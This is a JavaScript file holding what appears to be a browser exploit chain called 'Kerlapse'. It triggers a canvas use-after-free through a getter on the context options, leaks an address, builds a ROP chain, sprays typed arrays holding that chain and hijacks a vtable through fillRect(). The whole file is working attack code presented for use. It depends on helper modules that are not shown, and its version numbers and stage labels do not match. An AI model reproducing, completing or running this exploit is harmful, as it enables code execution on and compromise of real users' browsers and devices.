window.runKerlapseV68 = async function() {
    KerUtils.log("Main", "=== STARTING KERLAPSE V84 ===", "info");

    try {
        KerUtils.log("Stage 1", "Triggering Canvas UAF...", "info");
        // Reduziert auf 10 Canvases, um Speicher zu sparen
        for(let i=0; i<10; i++) { let c = document.createElement('canvas'); c.getContext('2d'); }
        
        const canvas = document.createElement('canvas');
        canvas.width = 768; canvas.height = 768;
        document.body.appendChild(canvas);

        let staleWrapper = null;
        try {
            canvas.getContext('bitmaprenderer', {
                get alpha() {
                    staleWrapper = canvas.getContext('2d');
                    staleWrapper.lineWidth = 11.110011;
                    return false;
                }
            });
        } catch (e) { KerUtils.log("Stage 1", "UAF Ex: " + e.message, "error"); }
        
        if (!staleWrapper) throw new Error("UAF failed.");
        await new Promise(r => setTimeout(r, 150));
        KerUtils.log("Stage 2", "UAF Triggered. Overlap set.", "success");

        let structArr = KerRop.buildStruct(KerOffsets.TARGET_WRITE);
        let structAddress = await KerAddrof.leakAddress(staleWrapper, structArr);
        
        if (structAddress === '0x0') KerUtils.log("Stage 3", "WARNING: Leak failed.", "error");

        let ropChain = KerRop.buildChain(structAddress);
        KerUtils.log("Stage 4", `Spraying ${KerOffsets.SPRAY_COUNT} arrays...`, "info");
        
        let spray = [];
        for (let i = 0; i < KerOffsets.SPRAY_COUNT; i++) {
            let arr = new BigUint64Array(KerOffsets.ARRAY_ELEMENTS);
            arr.set(ropChain, 0); 
            spray.push(arr);
        }

        KerUtils.log("Stage 6", "Triggering VTable Hijack via fillRect()...", "warn");
        staleWrapper.fillRect(0, 0, 10, 10);
        
        KerUtils.log("Stage 6", "SURVIVED: VTable Hijack failed.", "error");

    } catch(e) {
        KerUtils.log("FATAL", e.message, "error");
    }
};
